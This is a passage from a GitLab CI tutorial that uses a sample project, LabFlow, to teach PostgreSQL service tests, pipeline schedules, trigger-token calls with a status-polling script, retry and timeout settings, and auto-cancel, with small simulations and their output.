<li>The <code>DO $$ … $$</code> block is a piece of code run once. It tries to insert an overlapping booking. If refused, control jumps to <code>EXCEPTION WHEN exclusion_violation</code> and prints "OK": <strong>pass</strong>. If the insert succeeds, the following <code>RAISE EXCEPTION</code> makes <code>psql</code> fail: <strong>fail</strong>.</li>
</ul>
<p>Copy <code>cho-db.sh</code> and <code>tich-hop.sql</code> into <code>labflow/ci/</code>. Before pushing, try it on your own machine:</p>
<pre><code class="language-bash">docker run -d --rm --name lf-db -e POSTGRES_USER=labflow -e POSTGRES_DB=labflow_test &#92;
  -e POSTGRES_HOST_AUTH_METHOD=trust postgres:17-alpine
until docker exec lf-db pg_isready -h 127.0.0.1 -U labflow -d labflow_test; do sleep 1; done
docker cp tich-hop.sql lf-db:/tmp/tich-hop.sql
docker exec lf-db psql -U labflow -d labflow_test -v ON_ERROR_STOP=1 -f /tmp/tich-hop.sql
docker stop lf-db</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Docker/PostgreSQL to use) — on your machine you should see:</strong> the <code>until</code> loop ends once the database accepts connections; <code>psql</code> creates the table, inserts two back-to-back bookings and prints a NOTICE starting with "OK" saying the database blocked the overlap. <strong>Done when:</strong> <code>psql</code> exits 0. Remove the <code>EXCLUDE</code> line (and the comma before it), repeat, and <code>psql</code> must fail with the error raised by the <code>DO</code> block.</p></div>
<p>When a service misbehaves, set <code>CI_DEBUG_SERVICES: "true"</code> for a while so service logs appear in the job log. The docs warn it can reveal even masked variables, so switch it off right after. For services to reach each other, enable the <code>FF_NETWORK_PER_BUILD</code> flag.</p>

<h3>Pipeline schedules: the cron lives in GitLab, not on your machine</h3>
<p><strong>cron</strong> writes a schedule in five fields: minute, hour, day of month, month, weekday. <code>0 2 * * *</code> is 02:00 every day. In GitLab the schedule is <strong>not written in YAML</strong>. Create it under <em>Build → Pipeline schedules → New schedule</em>: description, cron pattern, time zone, target branch or tag, variables if needed, and the activate box. In the API the time zone field is <code>cron_timezone</code> and defaults to UTC.</p>
<table><thead><tr><th>Remember</th><th>Consequence</th></tr></thead><tbody>
<tr><td>The pipeline runs with the <strong>schedule owner's permissions</strong></td><td>If the owner is blocked or removed, the schedule can become Inactive. A Maintainer or Owner uses "Take ownership".</td></tr>
<tr><td>A schedule on a protected branch needs merge permission on that branch</td><td>If only Maintainers may merge into <code>main</code>, an intern with the Developer role cannot schedule it.</td></tr>
<tr><td>GitLab's scheduler has its own tick (GitLab.com: <code>*/5 * * * *</code>)</td><td>A schedule cannot run more often than that, and the real time may be later than the minute you wrote.</td></tr>
<tr><td>GitLab.com Free: at most 10 schedules per project, 24 pipelines per day per schedule</td><td>A denser schedule is slowed down. Paid and self-managed limits differ.</td></tr>
<tr><td>The ▶ button runs a schedule now, at most once a minute</td><td>A manual run uses <strong>your</strong> permissions, not the owner's. Green by hand does not prove green on the clock.</td></tr>
</tbody></table>
<p>Three trial schedules for LabFlow, saved as <code>lich.yml</code> (<code>mui</code> is the hour offset from UTC; the file feeds the simulation, GitLab never reads it):</p>
<pre><code class="language-yaml"># Three trial schedules for LabFlow
- { ten: smoke đêm, cron: '0 2 * * *', mui: 7 }
- { ten: kiểm đầu giờ làm, cron: '7 8 * * 1-5', mui: 7 }
- { ten: kiểm liên tục, cron: '*/30 * * * *', mui: 7 }</code></pre>
<p>Save the program as <code>04-lich.mjs</code>:</p>
<pre><code class="language-javascript">// SIMULATION of pipeline schedules: cron, time zone, scheduler tick, daily ceiling.
import fs from 'node:fs';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab thật) — số liệu theo docs.gitlab.com/user/gitlab_com');
const NHIP = 5;      // GitLab.com: the scheduler runs on */5
const TRAN = 24;     // Free tier: pipelines per day for ONE schedule

const khop = (o, v) =&gt; o.split(',').some((m) =&gt; {
  const [dai, buoc = '1'] = m.split('/');
  if (dai === '*') return v % Number(buoc) === 0;   // enough for minute and hour fields (they start at 0)
  const [a, b = a] = dai.split('-').map(Number);
  return v &gt;= a &amp;&amp; v &lt;= b &amp;&amp; (v - a) % Number(buoc) === 0;
});
const hai = (n) =&gt; String(n).padStart(2, '0');
const THU = ['CN', 'T2', 'T3', 'T4', 'T5', 'T6', 'T7'];
const ghi = (d) =&gt; &#96;&#36;{THU[d.getUTCDay()]} &#36;{hai(d.getUTCHours())}:&#36;{hai(d.getUTCMinutes())}&#96;;

for (const l of yaml.load(fs.readFileSync(new URL('lich.yml', import.meta.url), 'utf8'))) {
  const [phut, gio, , , thu] = l.cron.split(' ');     // day and month fields are always * here
  const khopLich = [];
  // t is wall-clock time in the schedule's zone, starting Monday 7 Dec 2026 00:00
  for (let i = 0; i &lt; 7 * 24 * 60; i++) {
    const t = new Date(Date.UTC(2026, 11, 7, 0, i));
    if (khop(phut, t.getUTCMinutes()) &amp;&amp; khop(gio, t.getUTCHours()) &amp;&amp; khop(thu, t.getUTCDay())) khopLich.push(t);
  }
  const t = khopLich[0];
  const trongNgay = khopLich.filter((x) =&gt; x.getUTCDate() === t.getUTCDate());
  const tao = new Date(Math.ceil(t / (NHIP * 60000)) * NHIP * 60000);
  console.log(&#96;&#36;{l.ten} [&#36;{l.cron}] múi +&#36;{l.mui}&#96;);
  console.log(&#96;  lần đầu: &#36;{ghi(t)} giờ địa phương = &#36;{ghi(new Date(t - l.mui * 3600000))} UTC&#96;);
  console.log(&#96;  bộ lập lịch nhặt sớm nhất lúc &#36;{ghi(tao)}&#96;);
  console.log(&#96;  &#36;{trongNgay.length} lần/ngày&#96; + (trongNgay.length &gt; TRAN ? &#96; &gt; trần &#36;{TRAN} của gói Free&#96; : ''));
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — số liệu theo docs.gitlab.com/user/gitlab_com
smoke đêm [0 2 * * *] múi +7
  lần đầu: T2 02:00 giờ địa phương = CN 19:00 UTC
  bộ lập lịch nhặt sớm nhất lúc T2 02:00
  1 lần/ngày
kiểm đầu giờ làm [7 8 * * 1-5] múi +7
  lần đầu: T2 08:07 giờ địa phương = T2 01:07 UTC
  bộ lập lịch nhặt sớm nhất lúc T2 08:10
  1 lần/ngày
kiểm liên tục [*/30 * * * *] múi +7
  lần đầu: T2 00:00 giờ địa phương = CN 17:00 UTC
  bộ lập lịch nhặt sớm nhất lúc T2 00:00
  48 lần/ngày &gt; trần 24 của gói Free</div>
<p>Three things to see: 02:00 in Vietnam is 19:00 UTC <strong>the previous day</strong>; minute 07 waits for the minute-10 tick; a 30-minute schedule exceeds the Free ceiling. The simulation assumes the scheduler picks it up at the first tick; a real queue can add delay. It also understands only the cron forms used here.</p>

<h3>Which jobs run on schedule</h3>
<p>A scheduled pipeline reads the same CI file. For a night-only job use <code>rules</code> with <code>$CI_PIPELINE_SOURCE == "schedule"</code>, as <code>smoke-dem</code> does. For a job that must <strong>not</strong> run at night (a deploy), exclude it, as <code>deploy-thu</code> does. Save as <code>05-nguon.mjs</code>:</p>
<pre><code class="language-javascript">// SIMULATION: one CI file, which jobs exist for each pipeline source.
import fs from 'node:fs';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/jobs/job_rules');
const doc = () =&gt; yaml.load(fs.readFileSync(new URL('labflow.gitlab-ci.yml', import.meta.url), 'utf8'));

// understands only the three operators used here: ==, != and &amp;&amp;
const dung = (bieuThuc, v) =&gt; bieuThuc.split('&amp;&amp;').every((m) =&gt; {
  const gt = (x) =&gt; (x.startsWith('$') ? v[x.slice(1)] ?? '' : x.replaceAll('"', ''));
  const [trai, phep, phai] = m.trim().split(/&#92;s+/);
  if (!phep) return gt(trai) !== '';
  return phep === '==' ? gt(trai) === gt(phai) : gt(trai) !== gt(phai);
});
// first matching rule wins; no match means absent
const qua = (rules, v) =&gt; {
  const r = rules.find((x) =&gt; !x.if || dung(x.if, v));
  return Boolean(r) &amp;&amp; r.when !== 'never';
};
function pipeline(ci, v) {
  if (!qua(ci.workflow.rules, v)) return '(không có pipeline)';
  return Object.entries(ci)
    .filter(([ten, j]) =&gt; j.script &amp;&amp; (!j.rules || qua(j.rules, v)))
    .map(([ten]) =&gt; ten).join(', ');
}

const main = { CI_COMMIT_BRANCH: 'main', CI_DEFAULT_BRANCH: 'main' };
const nguon = [
  ['push main', { ...main, CI_PIPELINE_SOURCE: 'push' }],
  ['lịch trên main', { ...main, CI_PIPELINE_SOURCE: 'schedule' }],
  ['trigger token', { ...main, CI_PIPELINE_SOURCE: 'trigger' }],
  ['lịch, main đang có MR mở', { ...main, CI_PIPELINE_SOURCE: 'schedule', CI_OPEN_MERGE_REQUESTS: 'x!1' }],
];
for (const [ten, v] of nguon) console.log(&#96;&#36;{ten}: &#36;{pipeline(doc(), v)}&#96;);

console.log('--- nếu xoá dòng cho phép "schedule" trong workflow:rules');
const sai = doc();
sai.workflow.rules = sai.workflow.rules.filter((r) =&gt; !r.if.includes('"schedule"'));
for (const [ten, v] of [nguon[1], nguon[3]]) console.log(&#96;&#36;{ten}: &#36;{pipeline(sai, v)}&#96;);</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/jobs/job_rules
push main: test, test-tich-hop, deploy-thu
lịch trên main: test, test-tich-hop, smoke-dem
trigger token: test, test-tich-hop, deploy-thu
lịch, main đang có MR mở: test, test-tich-hop, smoke-dem
--- nếu xoá dòng cho phép "schedule" trong workflow:rules
lịch trên main: test, test-tich-hop, smoke-dem
lịch, main đang có MR mở: (không có pipeline)</div>
<p>The last two lines are a real trap: the rule "no branch pipeline while the branch has an open merge request" (against duplicate pipelines, lesson 6.4) also swallows the scheduled pipeline unless the line allowing <code>schedule</code> comes <strong>before</strong> it. No pipeline means nothing turns red. The simulation knows only <code>==</code>, <code>!=</code>, <code>&amp;&amp;</code> and ignores <code>rules:changes</code>.</p>
<p>If several schedules must do different things, give each a variable and test it in <code>rules</code>. A schedule variable is a pipeline variable, so the minimum-role setting from lesson 7.4 may block it; read GitLab's error before widening permissions.</p>
<p><strong>A schedule that does not run is silent.</strong> In the GitLab.com incident of 31/01/2017, several backup mechanisms turned out not to be working the way people thought. The lesson for timed work: do not only alert on red; have a way to notice "the time has passed and there is no green result", and now and then check that schedules are still Active.</p>

<h3>Trigger tokens and the API: letting another system press the button</h3>
<p>Example: after the front-end repository releases, the API repository's smoke test should run again. An <strong>API</strong> is the door through which programs give GitLab orders. Three kinds of "key" are common:</p>
<table><thead><tr><th>Key</th><th>Calls</th><th>CI_PIPELINE_SOURCE</th><th>Notes</th></tr></thead><tbody>
<tr><td>Trigger token (Settings → CI/CD → Pipeline trigger tokens; needs Maintainer or Owner)</td><td><code>POST /projects/:id/trigger/pipeline</code></td><td><code>trigger</code></td><td>Carries the permissions of the user tied to it; remove with Revoke.</td></tr>
<tr><td><code>CI_JOB_TOKEN</code> (temporary token of a running job)</td><td>the same path, called from a job</td><td><code>pipeline</code></td><td>The target project must allowlist the calling project.</td></tr>
<tr><td>Access token with the <code>api</code> scope</td><td><code>POST /projects/:id/pipeline</code></td><td><code>api</code></td><td>Far wider power. Project access tokens on GitLab.com need a paid tier.</td></tr>
</tbody></table>
<p>A system that can only send webhooks (automatic HTTP notices), and cannot add form fields, has to put the token in the URL: <code>/api/v4/projects/&lt;id&gt;/ref/&lt;branch&gt;/trigger/pipeline?token=…</code>; the webhook body is in the file that <code>TRIGGER_PAYLOAD</code> points to. To start another project from inside a CI file, the <code>trigger:</code> keyword of <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-1-needs-dag">lesson 7.1</a> is simpler.</p>
<p>Calling is not finishing: the reply only says the pipeline <strong>was created</strong>. The script must ask for the status until there is a result, with a deadline. Save as <code>goi-pipeline.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Usage: ./goi-pipeline.sh [branch]. Needs GITLAB_URL PROJECT_ID TRIGGER_TOKEN READ_TOKEN.
set -euo pipefail
: "&#36;{GITLAB_URL:?}" "&#36;{PROJECT_ID:?}" "&#36;{TRIGGER_TOKEN:?}" "&#36;{READ_TOKEN:?}"
nhanh="&#36;{1:-main}"
api="$GITLAB_URL/api/v4/projects/$PROJECT_ID"

# the token goes through stdin, not through the argument list that ps can see
tao="$(printf '%s' "$TRIGGER_TOKEN" | curl -sS --fail-with-body --max-time 20 &#92;
  --form "token=&lt;-" --form "ref=$nhanh" "$api/trigger/pipeline")"
id="$(jq -er .id &lt;&lt;&lt;"$tao")"
echo "đã tạo pipeline $id trên $nhanh"

for _ in $(seq 1 "&#36;{SO_LAN:-60}"); do
  tt="$(printf 'PRIVATE-TOKEN: %s&#92;n' "$READ_TOKEN" |
    curl -sS --fail-with-body --max-time 20 --header @- "$api/pipelines/$id" | jq -er .status)"
  echo "trạng thái: $tt"
  case "$tt" in
    success) exit 0 ;;
    failed | canceled | skipped) exit 1 ;;
    manual) exit 2 ;;
  esac
  sleep "&#36;{NHIP:-10}"
done
echo "hết giờ chờ, pipeline vẫn chưa xong" &gt;&amp;2
exit 3</code></pre>
<p><code>--form "token=&lt;-"</code> tells curl to read the value from standard input (stdin), and <code>--header @-</code> reads a header from stdin. The token never appears on the command line. Try it against a fake GitLab; save as <code>08-trigger.mjs</code>:</p>
<pre><code class="language-javascript">// Really runs goi-pipeline.sh (curl, jq) against a FAKE GitLab on 127.0.0.1.
import http from 'node:http';
import { execFile } from 'node:child_process';
import { fileURLToPath } from 'node:url';

console.log('MÔ PHỎNG (máy chủ giả, không phải GitLab thật) — đường dẫn theo docs.gitlab.com/ci/triggers');
const CONG = 20401;
const kich = fileURLToPath(new URL('goi-pipeline.sh', import.meta.url));
let trangThai = [];
const may = http.createServer((req, res) =&gt; {
  let than = '';
  req.on('data', (d) =&gt; { than += d; });
  req.on('end', () =&gt; {
    const tra = (ma, o) =&gt; { res.writeHead(ma, { 'content-type': 'application/json' }); res.end(JSON.stringify(o)); };
    if (req.method === 'POST' &amp;&amp; req.url === '/api/v4/projects/42/trigger/pipeline') {
      const dung = than.includes('token-gia-de-goi');
      console.log(&#96;  [máy chủ] POST trigger, token &#36;{dung ? 'đúng' : 'sai'}&#96;);
      return dung ? tra(201, { id: 1001, status: 'created' }) : tra(404, { message: '404 Not Found' });
    }
    if (req.url === '/api/v4/projects/42/pipelines/1001' &amp;&amp; req.headers['private-token'] === 'token-gia-de-doc') {
      return tra(200, { id: 1001, status: trangThai.shift() ?? 'running' });
    }
    return tra(401, { message: '401 Unauthorized' });
  });
});
await new Promise((r) =&gt; may.listen(CONG, '127.0.0.1', r));

const goi = (them) =&gt; new Promise((r) =&gt; {
  execFile('bash', [kich, 'main'], {
    timeout: 15000,
    env: {
      PATH: process.env.PATH, GITLAB_URL: &#96;http://127.0.0.1:&#36;{CONG}&#96;, PROJECT_ID: '42',
      TRIGGER_TOKEN: 'token-gia-de-goi', READ_TOKEN: 'token-gia-de-doc', NHIP: '0', ...them,
    },
  }, (loi, out, err) =&gt; r({ ma: loi?.code ?? 0, chu: out + err }));
});

try {
  for (const [ten, chuoi, them] of [
    ['pipeline xanh', ['pending', 'running', 'success'], {}],
    ['pipeline đỏ', ['running', 'failed'], {}],
    ['chờ quá lâu', [], { SO_LAN: '2' }],
    ['token sai', [], { TRIGGER_TOKEN: 'sai' }],
  ]) {
    console.log(&#96;--- &#36;{ten}&#96;);
    trangThai = [...chuoi];
    const r = await goi(them);
    process.stdout.write(r.chu);
    console.log(&#96;mã thoát: &#36;{r.ma}&#96;);
  }
} finally {
  may.close();
}</code></pre>
<div class="out">MÔ PHỎNG (máy chủ giả, không phải GitLab thật) — đường dẫn theo docs.gitlab.com/ci/triggers
--- pipeline xanh
  [máy chủ] POST trigger, token đúng
đã tạo pipeline 1001 trên main
trạng thái: pending
trạng thái: running
trạng thái: success
mã thoát: 0
--- pipeline đỏ
  [máy chủ] POST trigger, token đúng
đã tạo pipeline 1001 trên main
trạng thái: running
trạng thái: failed
mã thoát: 1
--- chờ quá lâu
  [máy chủ] POST trigger, token đúng
đã tạo pipeline 1001 trên main
trạng thái: running
trạng thái: running
hết giờ chờ, pipeline vẫn chưa xong
mã thoát: 3
--- token sai
  [máy chủ] POST trigger, token sai
curl: (22) The requested URL returned error: 404
mã thoát: 22</div>
<p><code>curl</code> and <code>jq</code> really run here; the server is fake, keeping only the paths and a few statuses, with no permissions or rate limits. Note the last case: real GitLab can also answer 404 when you use the wrong kind of token, so 404 does not prove "wrong project id".</p>
<h4>Passing variables with the trigger call</h4>
<p>The caller often needs to add "run for which environment, which version". Each variable is one form field, <code>--form "variables[VAR_NAME]=value"</code>; repeat it for more variables. This example sends <code>SMOKE_TARGET=staging</code> (it reuses the environment variables from part C below; not run in this lesson):</p>
<pre><code class="language-bash">printf '%s' "$TRIGGER_TOKEN" | curl -sS --fail-with-body --max-time 20 &#92;
  --form "token=&lt;-" --form "ref=main" &#92;
  --form "variables[SMOKE_TARGET]=staging" &#92;
  "$GITLAB_URL/api/v4/projects/$PROJECT_ID/trigger/pipeline"</code></pre>
<p>Inside the pipeline it is an ordinary CI/CD variable: <code>rules</code> compares the value to decide whether a job exists, and <code>script</code> reads it as <code>$SMOKE_TARGET</code>. The job below is an illustration and is not in the lesson's CI file; to try it, append it to that file:</p>
<pre><code class="language-yaml">smoke-theo-yeu-cau:
  stage: test
  rules:
    - if: $CI_PIPELINE_SOURCE == "trigger" &amp;&amp; $SMOKE_TARGET == "staging"
  script:
    - echo "smoke test target = $SMOKE_TARGET"</code></pre>
<p>With no variable, or another value, this job is not in the pipeline. If the value comes from a source you do not control, use <code>--form-string</code> for that field: with <code>--form</code>, curl reads a value starting with <code>@</code> or <code>&lt;</code> as "take it from a file".</p>
<div class="callout warn"><p><strong>A variable sent this way is a pipeline variable.</strong> It overrides a variable of the same name in the YAML file and in project settings, so whoever holds the token can change how jobs behave. The minimum-role setting for pipeline variables (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">lesson 7.4</a>) may block the call, with the error "Insufficient permissions to set pipeline variables". Do not casually send secrets this way: Maintainers and Owners can see the values on the job page, and anything <code>script</code> prints ends up in the log. Keep secrets in project variables.</p></div>
<div class="callout danger"><p><strong>The attacker's view.</strong> GitLab's docs warn that a leaked trigger token could be used to force an unscheduled deployment or to try to get CI/CD variables. Look at this lesson's CI file: triggering <code>main</code> runs <code>deploy-thu</code>. Defence: keep the token in a masked variable; never paste it into chat; one token per calling system so each can be revoked; never ship it in web or app front-end code.</p><p><strong>Token in the URL or in the form?</strong></p><ul><li><strong>A script you write</strong> (like <code>goi-pipeline.sh</code>): send the token as a form field, never glued into the URL.</li><li><strong>A webhook from another system:</strong> this is the unavoidable exception, because the token has to be in the <code>?token=…</code> URL. Then <strong>treat the whole URL as a secret</strong>: it may sit in the sender's logs or settings page. Give that webhook its own token, and Revoke it as soon as you suspect a leak.</li></ul></div>

<h3>timeout and retry: when to give up, when to try again</h3>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Runner</span><span class="lz-v">The runner's "Maximum job timeout" is a hard ceiling no job can pass.</span></div>
<div class="lz-layer"><span class="lz-k">Job</span><span class="lz-v">timeout: 10 minutes. May exceed the project value, never the runner ceiling.</span></div>
<div class="lz-layer"><span class="lz-k">Project</span><span class="lz-v">Settings → CI/CD → General pipelines → Timeout, 60 minutes by default; used when the job says nothing.</span></div>
</div>
<p>A hung job (a test waiting for a port that never opens) holds the runner until the limit while others queue. Set <code>timeout</code> to the real duration plus a margin.</p>
<p><code>retry</code> reruns a failed job, at most 2 extra times, 0 by default. <code>retry:when</code> picks which failures qualify. <code>runner_system_failure</code> is trouble on the build machine, <code>api_failure</code> is a problem talking to GitLab, <code>script_failure</code> is your command exiting non-zero. Save as <code>07-retry.mjs</code>:</p>
<pre><code class="language-javascript">// SIMULATION of the test job's retry, plus how reruns hide a flaky test.
import fs from 'node:fs';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (retry)');
const ci = yaml.load(fs.readFileSync(new URL('labflow.gitlab-ci.yml', import.meta.url), 'utf8'));
const { max, when } = ci.test.retry;

for (const lyDo of ['runner_system_failure', 'api_failure', 'script_failure']) {
  const lan = when.includes(lyDo) ? 1 + max : 1;
  console.log(&#96;&#36;{lyDo}: chạy tối đa &#36;{lan} lần&#96;);
}

console.log('--- giả định: một test hỏng ngẫu nhiên 1 lần trong 5, các lần độc lập');
const p = 0.2;
for (const them of [0, 1, 2]) {
  console.log(&#96;retry &#36;{them}: job đỏ với xác suất &#36;{(100 * p ** (them + 1)).toFixed(1)}%&#96;);
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (retry)
runner_system_failure: chạy tối đa 3 lần
api_failure: chạy tối đa 3 lần
script_failure: chạy tối đa 1 lần
--- giả định: một test hỏng ngẫu nhiên 1 lần trong 5, các lần độc lập
retry 0: job đỏ với xác suất 20.0%
retry 1: job đỏ với xác suất 4.0%
retry 2: job đỏ với xác suất 0.8%</div>
<p>The arithmetic rests on the assumption printed in the output: 0.2 cubed is 0.008. The flaky test nearly vanishes from view while the fault remains. GitLab also has <code>retry:exit_codes</code> to retry only on chosen exit codes. Newer versions split out more system failure types (for example <code>runner_interrupted</code> from 19.1); check your server version first.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — <code>retry: 2</code> for everything.</strong> That short form also reruns <code>script_failure</code>: a real bug costs three times the time and a random bug hides. For deploy jobs automatic retry is riskier still if the script cannot safely run twice.</p></div>

<h3>Cancelling the old pipeline when a new commit arrives</h3>
<p>You push three times in five minutes. The first two pipelines test outdated code and occupy runners. Three things decide it (the third has a default):</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Project setting</span><span class="lz-d">Settings → CI/CD → General pipelines → enable "Auto-cancel redundant pipelines".</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">interruptible: true</span><span class="lz-d">Marks which jobs may be abandoned. The default is false.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">workflow:auto_cancel</span><span class="lz-d">on_new_commit chooses how; without it you get conservative.</span></div>
</div>
<table><thead><tr><th>on_new_commit</th><th>What it cancels in the old pipeline</th></tr></thead><tbody>
<tr><td><code>conservative</code></td><td>The whole pipeline, but only if no <code>interruptible: false</code> job has started.</td></tr>
<tr><td><code>interruptible</code></td><td>Only jobs with <code>interruptible: true</code>.</td></tr>
<tr><td><code>none</code></td><td>Nothing.</td></tr>
</tbody></table>
<p>Save as <code>06-huy.mjs</code>:</p>
<pre><code class="language-javascript">// SIMULATION: a new commit arrives; which jobs of the old pipeline are cancelled.
import fs from 'node:fs';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (workflow:auto_cancel)');
const ci = yaml.load(fs.readFileSync(new URL('labflow.gitlab-ci.yml', import.meta.url), 'utf8'));
const JOB = ['test', 'test-tich-hop', 'deploy-thu'];   // the pipeline of a push to main

function huy(cheDo, tt, matDinh) {
  const ngat = (t) =&gt; ci[t].interruptible ?? matDinh ?? false;
  const conLai = JOB.filter((t) =&gt; tt[t] !== 'xong');
  if (cheDo === 'none') return [];
  if (cheDo === 'interruptible') return conLai.filter(ngat);
  // conservative: once a non-interruptible job has started, keep everything
  const daChan = JOB.some((t) =&gt; tt[t] !== 'chờ' &amp;&amp; !ngat(t));
  return daChan ? [] : conLai;
}

const luc = [
  ['đang test', { test: 'chạy', 'test-tich-hop': 'chạy', 'deploy-thu': 'chờ' }],
  ['đang deploy', { test: 'xong', 'test-tich-hop': 'xong', 'deploy-thu': 'chạy' }],
  ['một test đã xong', { test: 'xong', 'test-tich-hop': 'chạy', 'deploy-thu': 'chờ' }],
];
const matDinh = ci.default.interruptible;
for (const cheDo of ['conservative', 'interruptible', 'none']) {
  console.log(&#96;== on_new_commit: &#36;{cheDo}&#96;);
  for (const [ten, tt] of luc) console.log(&#96;  &#36;{ten}: huỷ [&#36;{huy(cheDo, tt, matDinh).join(', ')}]&#96;);
}
console.log('== conservative, nhưng QUÊN default interruptible: true');
for (const [ten, tt] of luc) console.log(&#96;  &#36;{ten}: huỷ [&#36;{huy('conservative', tt, undefined).join(', ')}]&#96;);</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (workflow:auto_cancel)
== on_new_commit: conservative
  đang test: huỷ [test, test-tich-hop, deploy-thu]
  đang deploy: huỷ []
  một test đã xong: huỷ [test-tich-hop, deploy-thu]
== on_new_commit: interruptible
  đang test: huỷ [test, test-tich-hop]
  đang deploy: huỷ []
  một test đã xong: huỷ [test-tich-hop]
== on_new_commit: none
  đang test: huỷ []
  đang deploy: huỷ []
  một test đã xong: huỷ []
== conservative, nhưng QUÊN default interruptible: true
  đang test: huỷ []
  đang deploy: huỷ []
  một test đã xong: huỷ []</div>
<p>This simulates one older pipeline on the same branch; it ignores merge request and child pipelines. Rerunning with "New pipeline" on the same commit cancels nothing.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — auto-cancel is on, yet nothing is cancelled.</strong> <code>interruptible</code> defaults to <code>false</code>. Under <code>conservative</code>, as soon as the first job runs the whole pipeline is "protected". Do this: <code>default: interruptible: true</code>, then write <code>interruptible: false</code> on exactly the jobs that must not be cut.</p></div>
<p><strong>Never cut a deploy.</strong> Stopping while containers or the database schema are changing leaves a half-old, half-new system. <code>resource_group: staging</code> adds a second layer: jobs of the same group do not run at once: one runs and the others wait (creation order is not promised by default). The consequence: an <strong>older</strong> deploy can run after a newer one and overwrite it. Fix it by setting <code>process_mode: oldest_first</code> on the resource group (through the resource group API, not in YAML), or by enabling "Prevent outdated deployment jobs" for jobs that have an <code>environment</code> (this lesson's <code>deploy-thu</code> declares none yet); see <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">lesson 8.2</a>. cuongthai.com paid for this: on 03/07/2026 and 06/07/2026 automatic deploys raced each other, giving 500 errors and then a container dead with <code>Exited (137)</code>. See also <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-3-deploy-vps">lesson 8.3</a>.</p>

<h3>Three platforms side by side</h3>
<table><thead><tr><th>Task</th><th>GitHub Actions</th><th>Jenkins</th><th>GitLab CI</th></tr></thead><tbody>
<tr><td>Temporary database</td><td><code>services:</code></td><td>sidecar container through the Docker Pipeline plugin (<code>withRun</code>)</td><td><code>services:</code></td></tr>
<tr><td>Clock</td><td><code>on: schedule</code> in the file</td><td><code>triggers { cron(...) }</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-4-trigger">lesson 2.4</a>)</td><td>Pipeline schedules page, outside the file</td></tr>
<tr><td>Called from outside</td><td><code>workflow_dispatch</code>, <code>repository_dispatch</code></td><td>remote trigger, REST API</td><td>trigger token, Pipelines API</td></tr>
<tr><td>Time limit, retry</td><td><code>timeout-minutes</code>; no built-in retry key for a job (rerun by hand, or use an action or a loop)</td><td><code>options { timeout(...); retry(2) }</code>: <code>retry(2)</code> means 2 runs in <strong>total</strong> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-2-dieu-kien">lesson 2.2</a>)</td><td><code>timeout</code>, <code>retry</code>: <code>retry: 2</code> means 2 <strong>extra</strong> runs, at most 3 in total</td></tr>
<tr><td>Cancel the older run</td><td><code>concurrency: cancel-in-progress</code></td><td><code>disableConcurrentBuilds(abortPrevious: true)</code></td><td><code>interruptible</code> + <code>auto_cancel</code></td></tr>
</tbody></table>

<h3>Step by step on your GitLab</h3>
<p><strong>A. Integration test.</strong> Inside <code>labflow</code>:</p>
<pre><code class="language-bash">cp ../b75/cho-db.sh ../b75/tich-hop.sql ci/
cp ../b75/labflow.gitlab-ci.yml .gitlab-ci.yml
git add .gitlab-ci.yml ci
git update-index --chmod=+x ci/cho-db.sh
git commit -m "ci: test tich hop voi postgres"
git push</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab Runner) — on your machine you should see:</strong> the <code>test-tich-hop</code> log starts the service, then prints the ready line of <code>cho-db.sh</code> and the NOTICE from the SQL file. <strong>Done when:</strong> the job is green; renaming <code>alias: db</code> while keeping <code>DATABASE_URL</code> makes it fail in <code>cho-db.sh</code>.</p></div>
<p><strong>B. Schedule.</strong> Create one on <code>main</code> with <code>0 2 * * *</code>, time zone Hanoi, then press ▶.</p>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab) — on your machine you should see:</strong> a new pipeline marked as scheduled, with <code>test</code>, <code>test-tich-hop</code>, <code>smoke-dem</code> and no <code>deploy-thu</code>. <strong>Done when:</strong> exactly those three jobs. Then deactivate or delete the schedule.</p></div>
<p><strong>C. Trigger.</strong> Create a trigger token and a personal access token with the <code>read_api</code> scope (short expiry date). Run inside <code>b75</code>; <code>read -rs</code> hides what you paste:</p>
<pre><code class="language-bash">export GITLAB_URL=https://gitlab.com
export PROJECT_ID=123456   <span class="tok-comment"># use your own Project ID</span>
read -rs TRIGGER_TOKEN; export TRIGGER_TOKEN
read -rs READ_TOKEN; export READ_TOKEN
bash goi-pipeline.sh main; echo "mã thoát: $?"
unset TRIGGER_TOKEN READ_TOKEN</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine does not call GitLab) — on your machine you should see:</strong> a "pipeline created" line, a few status lines, and a pipeline with source trigger on GitLab. <strong>Done when:</strong> exit code 0 for a green pipeline. Afterwards revoke both tokens.</p></div>
